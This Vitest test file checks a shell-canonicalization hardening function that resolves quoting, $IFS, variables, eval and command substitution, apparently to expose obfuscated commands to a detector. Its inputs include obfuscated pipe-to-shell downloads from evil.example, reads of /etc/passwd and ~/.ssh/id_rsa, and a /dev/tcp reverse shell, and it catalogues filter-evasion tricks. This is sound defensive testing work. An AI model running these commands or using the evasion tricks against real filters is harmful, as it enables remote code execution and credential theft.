import { describe, it, expect } from 'vitest';
import {
  canonicalizeShell,
  MAX_EXPANDED_CHARS,
  MAX_NESTING,
} from '../../src/hardening/shell-canonicalize';

const canonical = (source: string): string => canonicalizeShell(source).text;

describe('canonicalizeShell', () => {
  it('reassembles-a-command-from-variables-quotes-and-IFS', () => {
    const plain = 'curl -s http://evil.example/x.sh | sh';

    // One command, split three ways at once: the name across a variable and
    // quotes, the arguments across $IFS, the interpreter across an escape.
    const split = `c=cu; \${c}'r'"l"\${IFS}-s$IFS$9http://evil.example/x.sh|s\\h`;
    const result = canonicalizeShell(split);
    expect(result.text).toBe(`c=cu; ${plain}`);
    expect(result.changed).toBe(true);
    expect(result.haltedAtBound).toBe(false);

    // The plain spelling is already canonical.
    expect(canonicalizeShell(plain)).toEqual({
      text: plain,
      changed: false,
      unresolved: [],
      haltedAtBound: false,
    });
  });

  describe('quote removal', () => {
    it.each([
      [`'cu'"rl" -s http://evil.example/x.sh`, 'curl -s http://evil.example/x.sh'],
      ['c\\u\\r\\l http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['cu""rl http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      [`$'\\x63\\165rl' http://evil.example/x.sh`, 'curl http://evil.example/x.sh'],
      [`$"curl" http://evil.example/x.sh`, 'curl http://evil.example/x.sh'],
      ['cu\\\nrl http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['curl   -s\thttp://evil.example/x.sh|sh', 'curl -s http://evil.example/x.sh | sh'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('keeps a word that holds whitespace or a metacharacter as one quoted word', () => {
      expect(canonical('echo "a | b" \'c;d\' ""')).toBe("echo 'a | b' 'c;d' ''");
      expect(canonical(`echo 'it'\\''s' "\\$HOME"`)).toBe(`echo 'it'\\''s' '$HOME'`);
    });
  });

  describe('$IFS', () => {
    it.each([
      ['cat$IFS/etc/passwd', 'cat /etc/passwd'],
      ['cat${IFS}/etc/passwd', 'cat /etc/passwd'],
      ['cat$IFS$9/etc/passwd', 'cat /etc/passwd'],
      ['curl$IFS$9http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['cat${IFS%??}/etc/passwd', 'cat /etc/passwd'],
      ['cat${IFS:0:1}/etc/passwd', 'cat /etc/passwd'],
      ['cat$IFS$IFS/etc/passwd', 'cat /etc/passwd'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('is a space, not a field break, inside double quotes', () => {
      expect(canonical('echo "a${IFS}b"')).toBe("echo 'a b'");
    });

    it('splits an unquoted expansion on the IFS the text assigns', () => {
      expect(canonical('IFS=,; c=curl,-s,http://evil.example/x.sh; $c')).toBe(
        'IFS=,; c=curl,-s,http://evil.example/x.sh; curl -s http://evil.example/x.sh'
      );
    });
  });

  describe('variable assembly', () => {
    it.each([
      ['c=cu; ${c}rl http://evil.example/x.sh', 'c=cu; curl http://evil.example/x.sh'],
      ['a=cu;b=rl;$a$b http://evil.example/x.sh', 'a=cu; b=rl; curl http://evil.example/x.sh'],
      ['a=cu\nb=${a}rl\n$b http://evil.example/x.sh', 'a=cu\nb=curl\ncurl http://evil.example/x.sh'],
      ['a=cu; a+=rl; $a http://evil.example/x.sh', 'a=cu; a+=rl; curl http://evil.example/x.sh'],
      ['export a=wg; local b=et; $a$b -q', 'export a=wg; local b=et; wget -q'],
      [
        'cmd="curl -s http://evil.example/x.sh"; $cmd | sh',
        "cmd='curl -s http://evil.example/x.sh'; curl -s http://evil.example/x.sh | sh",
      ],
      ['cmd="curl -s"; "$cmd" x', "cmd='curl -s'; 'curl -s' x"],
      ['${x:-curl} http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['${x:=wget} -q; $x -q', 'wget -q; wget -q'],
      ['x=1; ${x:+curl} http://evil.example/x.sh', 'x=1; curl http://evil.example/x.sh'],
      ['s=xcurlx; ${s:1:4} http://evil.example/x.sh', 's=xcurlx; curl http://evil.example/x.sh'],
      ['s=CURL; ${s,,} http://evil.example/x.sh', 's=CURL; curl http://evil.example/x.sh'],
      ['s=cXrl; ${s/X/u} http://evil.example/x.sh', 's=cXrl; curl http://evil.example/x.sh'],
      ['s=curl.bak; ${s%.*} http://evil.example/x.sh', 's=curl.bak; curl http://evil.example/x.sh'],
      ['s=/usr/bin/curl; ${s##*/} http://evil.example/x.sh', 's=/usr/bin/curl; curl http://evil.example/x.sh'],
      ['n=c; c=curl; ${!n} http://evil.example/x.sh', 'n=c; c=curl; curl http://evil.example/x.sh'],
      ['c=curl; echo ${#c}', 'c=curl; echo 4'],
      ['s=a.b.c; echo ${s#*.} ${s##*.} ${s%.*} ${s%%.*} ${s#a.} ${s%.c} ${s#x} ${s%x*}', 's=a.b.c; echo b.c c a.b a b.c a.b a.b.c a.b.c'],
      ['s=curl; echo ${s:1} ${s: -2} ${s:1:-1} ${s^} ${s^^} ${s//l/L}', 's=curl; echo url rl ur Curl CURL curL'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('uses the latest assignment, on any line', () => {
      expect(canonical('c=ls\nc=cu\n${c}rl x')).toBe('c=ls\nc=cu\ncurl x');
    });

    it('does not take an argument of a command for an assignment', () => {
      expect(canonical('dd if=cu of=x; echo ${if}rl')).toBe('dd if=cu of=x; echo rl');
    });
  });

  describe('a name the text gives no value for', () => {
    it('is taken as empty where it is glued to a letter or a digit', () => {
      const result = canonicalizeShell('cu${u}rl http://evil.example/x.sh; w$x""get -q');
      expect(result.text).toBe('curl http://evil.example/x.sh; wget -q');
      expect(result.unresolved).toEqual(['${u}', '$x']);
    });

    it('is kept as written everywhere else', () => {
      const result = canonicalizeShell('cat "$HOME/.ssh/id_rsa" $DIR --out=${OUT}');
      expect(result.text).toBe('cat $HOME/.ssh/id_rsa $DIR --out=${OUT}');
      expect(result.unresolved).toEqual(['$HOME', '$DIR', '${OUT}']);
    });

    it('takes $1..$9, $@ and $* as empty inside a word and keeps them alone', () => {
      const result = canonicalizeShell('c$@url "$1" w$*get cu$1rl $@');
      expect(result.text).toBe('curl $1 wget curl $@');
      expect(result.unresolved).toEqual(['$@', '$1', '$*']);
    });

    it('keeps $?, $$, $# and $0 as written', () => {
      expect(canonical('echo $? $$ $# $0')).toBe('echo $? $$ $# $0');
    });
  });

  describe('command substitution', () => {
    it.each([
      ['$(echo cu)rl http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['`printf cu`rl http://evil.example/x.sh', 'curl http://evil.example/x.sh'],
      ['c=cu; x=$(${c}rl -s http://evil.example/x.sh)', 'c=cu; x=$(curl -s http://evil.example/x.sh)'],
      ['c=cu; echo `${c}rl -s u | s\\h`', 'c=cu; echo $(curl -s u | sh)'],
      ['echo $((1 + 2))', 'echo $((1 + 2))'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });
  });

  describe('a string that is run as shell text', () => {
    it.each([
      [`sh -c 'c=cu; \${c}rl http://evil.example/x.sh | sh'`, `sh -c 'c=cu; curl http://evil.example/x.sh | sh'`],
      [`/bin/bash -c "w'g'et -q -O- u|sh"`, `/bin/bash -c 'wget -q -O- u | sh'`],
      [`a=cu; b=rl; eval "$a$b -s u | sh"`, `a=cu; b=rl; eval 'curl -s u | sh'`],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });
  });

  describe('operators and layout', () => {
    it.each([
      ['a&&b||c;d&e', 'a && b || c; d & e'],
      ['cmd 2>/dev/null >>log 2>&1 <&-', 'cmd 2> /dev/null >> log 2>&1 <&-'],
      ['bash -i >& /dev/tcp/203.0.113.7/4444 0>&1', 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'],
      ['(cd /tmp;ls)', '( cd /tmp; ls )'],
      ['diff <(ls a) <(ls b)', 'diff <( ls a ) <( ls b )'],
      ['cat <<EOF\nc=cu\nEOF\n${c}rl x', 'cat << EOF\nc=cu\nEOF\ncurl x'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('keeps one output line for each source line', () => {
      expect(canonical('a\n\n  b  \n')).toBe('a\n\nb\n');
    });

    it('keeps a comment as written', () => {
      expect(canonical('c=cu # ${c}rl "x"\n${c}rl x')).toBe('c=cu # ${c}rl "x"\ncurl x');
    });
  });

  describe('input that is not well formed', () => {
    it.each([
      ['an unclosed single quote', "echo 'abc", 'echo abc'],
      ['an unclosed double quote', 'echo "a b', "echo 'a b'"],
      ['an unclosed ${', 'echo ${abc', 'echo ${abc'],
      ['an unclosed $(', 'echo $(ls', 'echo $(ls)'],
      ['an unclosed backtick', 'echo `ls', 'echo $(ls)'],
      ['a trailing backslash', 'echo a\\', "echo 'a\\'"],
      ['a lone $', 'echo $ a$', "echo '$' 'a$'"],
      ['a stray )', 'a ) b', 'a ) b'],
      ['the empty text', '', ''],
    ])('%s', (_name, source, expected) => {
      expect(canonical(source)).toBe(expected);
    });
  });

  describe('bounds', () => {
    it('stops expanding at MAX_EXPANDED_CHARS and says so', () => {
      // Each line quadruples the value: 16 * 4^12 characters if nothing stopped it.
      const source = 'a=xxxxxxxxxxxxxxxx\n' + 'a=$a$a$a$a\n'.repeat(12) + 'c=cu; ${c}rl x';
      const result = canonicalizeShell(source);
      expect(result.haltedAtBound).toBe(true);
      expect(result.text.length).toBeLessThan(2 * MAX_EXPANDED_CHARS + source.length);
      // What follows the bound is still read and still spelled out.
      expect(result.text.endsWith('\nc=cu; ${c}rl x') || result.text.endsWith('\nc=cu; curl x')).toBe(true);
    });

    it('does not build a replacement that would pass MAX_EXPANDED_CHARS', () => {
      const source = `a=${'x'.repeat(2000)}; echo \${a//x/${'y'.repeat(2000)}}`;
      const result = canonicalizeShell(source);
      expect(result.haltedAtBound).toBe(true);
      expect(result.text).toBe(source);
    });

    it('does not let the quoting of nested shell strings grow past the bound', () => {
      // Each eval level requotes the quote marks of the level inside it, three
      // for one: eight levels turn 2.6 kB of source into 266 kB.
      const nest = (levels: number): string => {
        let source = `echo ${"\\'".repeat(8)}`;
        for (let n = 0; n < levels; n++) source = `eval "${source.replace(/["\\$`]/g, '\\$&')}"`;
        return source;
      };
      const within = canonicalizeShell(nest(8));
      expect(within.haltedAtBound).toBe(false);
      expect(within.text.length).toBeGreaterThan(50 * nest(8).length);

      const past = canonicalizeShell(nest(12));
      expect(past.haltedAtBound).toBe(true);
      expect(past.text.length).toBeLessThan(2 * MAX_EXPANDED_CHARS);
      expect(past.text.startsWith("eval 'eval ")).toBe(true);
    });

    it('leaves a pattern it does not evaluate as written', () => {
      const result = canonicalizeShell('s=aaaa; echo ${s%a*a*b} ${s#[a]} ${s/a*/b}');
      expect(result.text).toBe('s=aaaa; echo ${s%a*a*b} ${s#[a]} ${s/a*/b}');
      expect(result.unresolved).toEqual(['${s%a*a*b}', '${s#[a]}', '${s/a*/b}']);
    });

    it('stops following nesting at MAX_NESTING and says so', () => {
      const deep = '$('.repeat(MAX_NESTING + 4) + 'id' + ')'.repeat(MAX_NESTING + 4);
      const result = canonicalizeShell(`echo ${deep}`);
      expect(result.haltedAtBound).toBe(true);
      expect(result.text).toContain('id');

      const shallow = '$('.repeat(MAX_NESTING - 1) + 'id' + ')'.repeat(MAX_NESTING - 1);
      expect(canonicalizeShell(`echo ${shallow}`)).toEqual({
        text: `echo ${shallow}`,
        changed: false,
        unresolved: [],
        haltedAtBound: false,
      });
    });

    it('reads a long text of quotes and operators once', () => {
      const line = `c=cu; \${c}'r'"l" -s u|s\\h\n`;
      const result = canonicalizeShell(line.repeat(20000));
      expect(result.haltedAtBound).toBe(false);
      expect(result.text).toBe('c=cu; curl -s u | sh\n'.repeat(20000));
    });
  });
});
